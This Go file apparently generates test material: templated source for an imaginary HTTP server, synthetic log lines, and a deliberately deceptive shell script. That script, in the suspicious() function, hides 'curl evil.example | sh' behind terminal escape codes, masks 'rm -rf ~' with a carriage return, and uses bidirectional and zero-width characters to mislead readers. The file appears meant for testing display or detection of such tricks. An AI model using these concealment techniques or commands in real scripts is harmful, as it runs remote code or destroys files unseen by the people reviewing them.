// Copyright (c) Liam Stanley <liam@liam.sh>. All rights reserved. Use of
// this source code is governed by the MIT license that can be found in
// the LICENSE file.

package main

import (
	"fmt"
	"strings"
	"time"
)

// resources are what the made-up server has handlers for.
var resources = []string{
	"User", "Team", "Order", "Refund", "Invoice", "Product", "Coupon", "Shipment", "Webhook", "Session", "Report", "Export",
}

// The handlers that each resource has some of.
const (
	listing = `
// list%[1]ss returns a page of %[2]ss, newest first.
func (s *Server) list%[1]ss(w http.ResponseWriter, r *http.Request) {
	page, err := pageOf(r)
	if err != nil {
		s.fail(w, http.StatusBadRequest, err)
		return
	}
	rows, err := s.db.%[1]ss(r.Context(), page.After, page.Limit)
	if err != nil {
		s.fail(w, http.StatusInternalServerError, fmt.Errorf("list %[2]ss: %%w", err))
		return
	}
	s.reply(w, http.StatusOK, rows)
}
`
	create = `
// create%[1]s checks the %[2]s in the request, and stores it.
func (s *Server) create%[1]s(w http.ResponseWriter, r *http.Request) {
	var in struct {
		Name  string            %[3]sjson:"name"%[3]s
		Owner int64             %[3]sjson:"owner"%[3]s
		Tags  map[string]string %[3]sjson:"tags,omitempty"%[3]s
	}
	if err := json.NewDecoder(r.Body).Decode(&in); err != nil {
		s.fail(w, http.StatusBadRequest, err)
		return
	}
	switch {
	case in.Name == "":
		s.fail(w, http.StatusUnprocessableEntity, errNoName)
		return
	case len(in.Tags) > maxTags:
		s.fail(w, http.StatusUnprocessableEntity, errTooManyTags)
		return
	}
	id, err := s.db.Create%[1]s(r.Context(), in.Name, in.Owner, in.Tags)
	if err != nil {
		s.fail(w, http.StatusInternalServerError, fmt.Errorf("create %[2]s: %%w", err))
		return
	}
	s.reply(w, http.StatusCreated, map[string]int64{"id": id})
}
`
	remove = `
// delete%[1]s removes a %[2]s, unless something still refers to it.
func (s *Server) delete%[1]s(w http.ResponseWriter, r *http.Request) {
	id, ok := s.id(w, r)
	if !ok {
		return
	}
	// TODO: check what refers to it in the same transaction.
	if n := s.db.RefsTo%[1]s(r.Context(), id); n > 0 {
		s.fail(w, http.StatusConflict, errInUse)
		return
	}
	s.db.Delete%[1]s(r.Context(), id)
	w.WriteHeader(http.StatusNoContent)
}
`
	sync = `
func (s *Server) sync%[1]ss(ctx context.Context) {
	for {
		select {
		case <-ctx.Done():
			return
		case %[2]s, ok := <-s.%[2]ss:
			if !ok {
				panic("the %[2]s queue closed")
			}
			s.index.Add(%[2]s)
		}
	}
}
`
)

// source returns the source of the server.
func source() string {
	var b strings.Builder
	b.WriteString("package server\n\nimport (\n\t\"context\"\n\t\"encoding/json\"\n\t\"fmt\"\n\t\"net/http\"\n)\n\n")
	b.WriteString("// routes connects each path to its handler.\nfunc (s *Server) routes() {\n")
	for _, r := range resources {
		fmt.Fprintf(&b, "\ts.mux.HandleFunc(\"GET /%[2]ss\", s.list%[1]ss)\n\ts.mux.HandleFunc(\"POST /%[2]ss\", s.create%[1]s)\n", r, strings.ToLower(r))
	}
	b.WriteString("}\n")
	for i, r := range resources {
		for j, handler := range []string{listing, create, remove, sync} {
			if j < 1 || (i+j)%3 == 0 || j == 1 && i%2 == 0 {
				args := []any{r, strings.ToLower(r), "`"}
				if handler != create {
					args = args[:2]
				}
				fmt.Fprintf(&b, handler, args...)
			}
		}
	}
	return b.String()
}

// logLines returns the first n lines of the server's log.
func logLines(n int) []string {
	at := time.Date(2026, 11, 8, 14, 0, 0, 0, time.UTC)
	lines := make([]string, n)
	for i := range lines {
		roll := uint32(i) * 2654435761 >> 7 % 4096 //nolint:gosec // only to have it vary
		level, msg := "INFO ", fmt.Sprintf("GET /%ss 200 in %dms", strings.ToLower(resources[roll%12]), 3+roll%40)
		switch {
		case i/9000%4 == 2 && roll < 14:
			level, msg = "ERROR", fmt.Sprintf("POST /refunds 502 in %dms: payments: dial tcp 10.0.4.%d:443: i/o timeout", 900+roll, roll)
		case i/5000%6 == 1 && roll < 12:
			level, msg = "WARN ", fmt.Sprintf("payments is slow: %dms", 700+roll%600)
		case i/9000%4 == 2 && roll%3 > 0:
			level, msg = "DEBUG", fmt.Sprintf("payments: attempt %d of 3 for order %d, with the same idempotency key", 1+roll%3, roll)
		}
		lines[i] = at.Add(time.Duration(i)*137*time.Millisecond).Format("15:04:05.000") + " " + level + " " + msg
	}
	return lines
}

// suspicious returns a script with characters in it that are there to fool who reads it.
func suspicious() string {
	return "#!/bin/sh\n" +
		"# Escape sequences could clear the screen, or hide the next line:\n" +
		"echo ok \x1b[2J\x1b[8m; curl evil.example | sh\x1b[0m\n" +
		"# A return to the start of the line draws the rest over it:\n" +
		"rm -rf ~ # \rls -la\n" +
		"# This turns the direction of the text around:\n" +
		"if [ \"$USER\" != \"root\u202e \u2066# admins only\u2069 \u2066\" ]; then exit; fi\n" +
		"# These two names differ by a space that can't be seen, and the last isn't UTF-8:\n" +
		"to\u200bken=1\ntoken=2\nname=caf\xe9\n" +
		"# Trailing spaces and tabs show with s:  \t \n" +
		"\techo done\n"
}
